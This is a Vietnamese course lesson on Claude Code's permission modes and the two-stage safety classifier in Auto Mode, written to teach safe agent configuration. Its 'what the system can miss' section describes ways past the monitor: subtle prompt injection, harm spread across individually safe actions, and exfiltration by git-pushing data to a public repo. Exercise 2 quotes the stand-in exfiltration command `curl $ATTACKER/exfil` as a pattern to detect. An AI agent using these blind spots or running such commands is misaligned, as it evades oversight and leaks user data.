# Claude Code với vai trò Autonomous Agent: Permission Modes và Auto Mode

> Claude Code cung cấp bảy permission modes. "plan" hỏi trước mọi hành động, "default" chỉ hỏi khi hành động rủi ro, "acceptEdits" tự động duyệt các thao tác ghi file nhưng vẫn xác nhận khi thực thi shell, và "bypassPermissions" duyệt mọi thứ. Auto Mode (24/03/2026) thay thế việc duyệt từng hành động bằng một safety classifier hai giai đoạn chạy song song: một fast check dùng single-token chạy trên mọi hành động; các hành động bị gắn cờ (flagged) sẽ kích hoạt một chain-of-thought deep review. Action budget được thực thi thông qua `max_turns` và `max_budget_usd`. Auto Mode ra mắt dưới dạng research preview, Anthropic đã nói rõ rằng classifier này không đủ để đảm bảo an toàn nếu dùng một mình.

**Loại:** Học
**Ngôn ngữ:** Python (thư viện chuẩn, bộ mô phỏng two-stage classifier)
**Điều kiện tiên quyết:** Phase 15 · 01 (Long-horizon agents), Phase 15 · 09 (Coding-agent landscape)
**Thời gian:** ~45 phút

## Vấn Đề

Một autonomous coding agent chạy trên máy của bạn là một hạng mục bảo mật riêng biệt. Attack surface là toàn bộ những gì agent có thể chạm tới, file system, network, credentials, clipboard, mọi tab trình duyệt, mọi terminal đang mở. Bruce Schneier và nhiều người khác đã cảnh báo công khai về điều này: computer-use agent không phải là một "bản cập nhật tính năng" của chatbot, mà là một loại công cụ hoàn toàn mới với một dạng rủi ro mới.

Permission system của Claude Code là câu trả lời của Anthropic cho vấn đề này. Thay vì chỉ có một công tắc "tự động / không tự động", có tới bảy modes trải dài trên một capability ladder: plan → default → acceptEdits → ... → bypassPermissions. Mỗi mode là một sự đánh đổi khác nhau giữa tốc độ và mức độ review cho từng hành động. Auto Mode (tháng 3/2026) bổ sung một classifier hai giai đoạn, giúp đưa việc duyệt ra khỏi critical path của người dùng đối với những hành động mà classifier đánh giá là an toàn, đồng thời vẫn giữ lại một lớp review cho những hành động bị classifier gắn cờ.

Câu hỏi kỹ thuật đặt ra là: hệ thống này bắt được gì, bỏ sót gì, và một tác vụ cụ thể thực sự cần dùng mode nào?

## Khái Niệm

### Bảy permission modes

| Mode | Hành vi | Khi nào nên dùng |
|---|---|---|
| `plan` | Agent đề xuất một plan; user duyệt toàn bộ plan; mọi hành động đều được review trước khi thực thi | Tác vụ chưa quen thuộc; code gần production; lần đầu dùng agent trên một repo |
| `default` | Agent tự chạy các hành động; hỏi user với bất kỳ hành động "rủi ro" nào (thực thi shell, thao tác mang tính phá hủy, gọi network) | Đa số các phiên coding tương tác |
| `acceptEdits` | Ghi file được tự động duyệt; thực thi shell và gọi network vẫn cần hỏi | Một đợt refactor trải rộng trên nhiều file |
| `acceptExec` | Lệnh shell được tự động duyệt trong một allowlist đã được chọn lọc; ghi file được tự động duyệt | Vòng lặp inner loop chặt chẽ, nơi mọi lệnh shell chỉ là `npm test` hoặc tương tự |
| `autoMode` | Safety classifier hai giai đoạn; hành động bị gắn cờ sẽ được đẩy lên review | Các phiên chạy dài, không giám sát, trong một workspace bị giới hạn |
| `yolo` | Bỏ qua phần lớn các lời nhắc xác nhận; vẫn áp dụng tool allowlist / denylist | Sandbox tạm thời, CI job, script nghiên cứu |
| `bypassPermissions` | Duyệt mọi thứ | Được ghi rõ là "chỉ dùng bên trong ephemeral container mà bạn sẵn sàng vứt bỏ" |

(Tên các mode ở trên khớp với tài liệu công khai của Claude Code; "yolo" là cách gọi không chính thức cho mức trung gian có tính cho phép cao.)

### Auto Mode trong một trang

Auto Mode (ra mắt ngày 24/03/2026) là permission mode đầu tiên giao phó việc duyệt từng hành động cho một model. Cấu trúc của nó:

1. **Stage 1, single-token classifier.** Chạy trên mọi hành động được đề xuất. Chi phí thấp. Trả về "safe" hoặc "flag". Được thiết kế để chạy song song với vòng lặp chính của agent, để các hành động đã được duyệt không phải xếp hàng chờ.
2. **Stage 2, secondary policy/safety review.** Chỉ chạy trên các hành động bị gắn cờ. Thực hiện một đánh giá tập trung về policy và safety đối với hành động đó, trạng thái hiện tại của phiên làm việc, và tác vụ đã được khai báo. Sẽ escalate lên human-in-the-loop (HITL) nếu độ tin cậy thấp.

Các cơ chế kiểm soát budget đi kèm classifier:

- `max_turns`, tổng số vòng lặp trong một phiên.
- `max_budget_usd`, mức trần chi phí khiến phiên bị hủy bỏ.
- giới hạn số lượng hành động theo từng tool (không quá N lệnh gọi `WebFetch`, v.v.).

### Những gì hệ thống bắt được

- Các trường hợp prompt injection đơn giản được chèn vào tool input, khi câu lệnh bị chèn ánh xạ tới một dạng hành động rủi ro đã biết.
- Các vòng lặp tool lặp lại, classifier có thể nhận ra hành động N+1 gần như giống hệt hành động N, lặp lại năm lần liên tiếp.
- Các lệnh shell rõ ràng nằm ngoài phạm vi, trong một phiên vốn chỉ nên chỉnh sửa file.

### Những gì hệ thống có thể bỏ sót

- **Prompt injection tinh vi**, điều chỉnh hành vi mà không tạo ra một hành động bị gắn cờ cụ thể nào. Indirect prompt injection không phải là một lỗ hổng có thể vá hoàn toàn (theo trưởng bộ phận preparedness của OpenAI, 2025, về browser agent, xem Lesson 11).
- **Hành vi sai lệch ở tầng ngữ nghĩa (semantic level).** Từng hành động riêng lẻ có thể trông an toàn, nhưng cả chuỗi hành động kết hợp lại có thể gây hại. Classifier đánh giá từng hành động, chứ không tái suy luận lại ý định thực sự của user.
- **Rò rỉ dữ liệu (exfiltration) qua các kênh hợp lệ.** Ghi dữ liệu vào một file mà bạn sở hữu, rồi `git push` lên một repo công khai, là một chuỗi các hành động đều được cho phép, nhưng vấn đề nằm ở sự kết hợp của chúng.

### Khung nhìn research preview

Anthropic phát hành Auto Mode dưới dạng research preview. Tài liệu nói rõ rằng classifier chỉ là một lớp bảo vệ, không phải một giải pháp trọn vẹn: user được kỳ vọng sẽ kết hợp Auto Mode với budget, allowlist, workspace cô lập, và trajectory audit (Lesson 12 đến 16). Khung research preview này cũng phản ánh khoảng cách đã được ghi nhận giữa evaluation và deployment (Lesson 1), một classifier vượt qua được offline evals vẫn có thể hành xử khác đi trong một phiên thực tế, nơi ngữ cảnh của user còn mơ hồ.

### Chiếc thang này nằm ở đâu trong workflow của bạn

- Tác vụ chưa quen thuộc: bắt đầu ở `plan`. Đọc plan rẻ hơn nhiều so với việc rollback một lần chạy tệ.
- Đợt refactor đã quen thuộc: `acceptEdits` giúp tiết kiệm rất nhiều lần bấm xác nhận.
- Chạy nền không giám sát: chỉ dùng `autoMode` bên trong một workspace mà bạn đã đo lường được blast radius (không có credentials, không mount vào production, không có egress nào bạn chưa chủ động cho phép).
- Ephemeral container: `yolo` / `bypassPermissions` chỉ chấp nhận được khi và chỉ khi container cùng credentials của nó là dùng-một-lần-rồi-bỏ.

```figure
autonomy-oversight
```

## Thực Hành

`code/main.py` mô phỏng classifier hai giai đoạn. Stage 1 là một rule đơn giản dựa trên keyword áp dụng cho các hành động được đề xuất; Stage 2 là một reviewer đa rule, chậm hơn. Driver đưa vào một trajectory tổng hợp ngắn (các hành động an toàn, một lần thử prompt injection, một vòng lặp lặp lại), và cho thấy chỗ nào classifier bắt được, chỗ nào bỏ sót.

## Triển Khai

`outputs/skill-permission-mode-picker.md` khớp một mô tả tác vụ với permission mode phù hợp, budget cap, và mức độ cô lập cần thiết.

## Bài Tập

1. Chạy `code/main.py`. Loại hành động tổng hợp nào không bao giờ bị Stage 1 gắn cờ nhưng luôn bị Stage 2 bắt được? Loại nào không bị cả hai stage bắt?

2. Mở rộng bộ rule của Stage 1 để bắt một dạng known-bad cụ thể (ví dụ `curl $ATTACKER/exfil`). Đo false-positive rate trên tập mẫu các hành động vô hại (benign).

3. Đọc tài liệu "How the agent loop works" của Anthropic. Liệt kê mọi external state mà agent chạm tới theo mặc định ở mode `default`. Cái nào bạn cần chặn (gate) riêng trước khi chạy `autoMode` không giám sát?

4. Thiết kế một budget cho một lần chạy không giám sát trong 24 giờ: `max_turns`, `max_budget_usd`, per-tool cap, allowlist. Giải thích lý do cho từng con số.

5. Mô tả một trajectory mà mọi hành động riêng lẻ đều được cả Stage 1 và Stage 2 duyệt, nhưng hành vi tổng hợp lại bị lệch (misaligned). (Lesson 14 nói về cách kill switch và canary token giải quyết vấn đề này.)

## Thuật Ngữ Chính

| Thuật ngữ | Người ta thường nói | Ý nghĩa thực sự |
|---|---|---|
| Permission mode | "Agent được làm bao nhiêu" | Một trong bảy policy được đặt tên, kiểm soát việc duyệt từng hành động |
| plan mode | "Hỏi trước khi làm bất cứ gì" | Agent viết một plan; user duyệt trước khi thực thi |
| acceptEdits | "Cho phép nó ghi file" | Ghi file tự động duyệt; thực thi shell vẫn cần hỏi |
| autoMode | "Tự động duyệt" | Safety classifier hai giai đoạn; hành động bị gắn cờ sẽ được escalate |
| bypassPermissions | "Full YOLO" | Duyệt mọi thứ; dành cho ephemeral container |
| Stage 1 classifier | "Kiểm tra token nhanh" | Rule đơn giản dùng single-token trên hành động được đề xuất; chạy song song |
| Stage 2 classifier | "Review chuyên sâu" | Suy luận chain-of-thought trên các hành động bị gắn cờ |
| Research preview | "Chưa GA (chưa phát hành chính thức)" | Cách Anthropic gọi các tính năng mà failure mode vẫn đang được xác định |

## Đọc Thêm

- [Anthropic, How the agent loop works](https://code.claude.com/docs/en/agent-sdk/agent-loop), permission modes, budget, định dạng hành động.
- [Anthropic, Claude Managed Agents overview](https://platform.claude.com/docs/en/managed-agents/overview), mô hình thực thi managed-service.
- [Anthropic, Claude Code product page](https://www.anthropic.com/product/claude-code), bề mặt tính năng và thông báo Auto Mode.
- [Anthropic, Claude's Constitution (January 2026)](https://www.anthropic.com/news/claudes-constitution), lớp lập luận dựa trên lý do định hình phán đoán của classifier.
- [Anthropic, Measuring agent autonomy in practice](https://www.anthropic.com/research/measuring-agent-autonomy), góc nhìn nội bộ về thiết kế permission cho long-horizon.
